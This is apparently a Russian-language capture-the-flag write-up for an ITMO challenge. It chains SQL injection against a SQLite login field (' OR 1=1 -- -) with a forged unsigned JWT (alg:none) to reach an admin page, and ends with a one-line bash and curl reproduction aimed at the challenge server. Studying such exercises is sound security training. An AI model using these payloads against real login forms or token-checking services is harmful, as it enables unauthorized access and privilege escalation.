
## Флаг

```
ITMO{sql_injection_to_unsigned_jwt_admin}
```


## обход аутентификации

Поле `username` подставляется в SQL-запрос без экранирования.

Диагностика диалекта БД — ввод `admin'#` вернул:

```
Database error: unrecognized token: "#"
```
это SQLite

```
username = ' OR 1=1 -- -
password = x
```

Ответ: `302 Found` + cookie с JWT:

```
Set-Cookie: auth=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJzdHVkZW50Iiwicm9sZSI6InVzZXIiLi4ufQ.; Path=/; HttpOnly; SameSite=Lax
```

Но это пользователь `student` с `role:user` — на `/admin` его не пускает.

## повышение привилегий до admin

Разбор выданного токена (три части через `.`):

| Часть | base64url-декод |
|-------|-----------------|
| header  | `{"alg":"none","typ":"JWT"}` |
| payload | `{"sub":"1","username":"student","name":"ITMO Student","role":"user","iat":...}` |
| signature | *(пусто)* |

Подделываем токен, меняя `role` на `admin` и оставляя пустую подпись:

```json
header:    {"alg":"none","typ":"JWT"}
payload:   {"sub":"1","username":"admin","role":"admin","iat":1782000655}
signature: (пусто)
```

Отправляем подделанный токен в cookie `auth=` на `GET /admin` → `200 OK` и
страница админки с флагом.

## Воспроизведение (одной командой)

```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
P=$(printf '{"sub":"1","username":"admin","role":"admin","iat":1782000655}' | openssl base64 -A | tr '+/' '-_' | tr -d '=')
curl -s -b "auth=$H.$P." http://89.169.160.128:8080/admin | grep -o 'ITMO{[^}]*}'
```

## Итог

1. **SQL Injection** (SQLite) → обход аутентификации, вход без пароля.
2. **JWT `alg:none`** → подделка токена без подписи, эскалация `user → admin`.

флаг (`sql_injection_to_unsigned_jwt_admin`) 
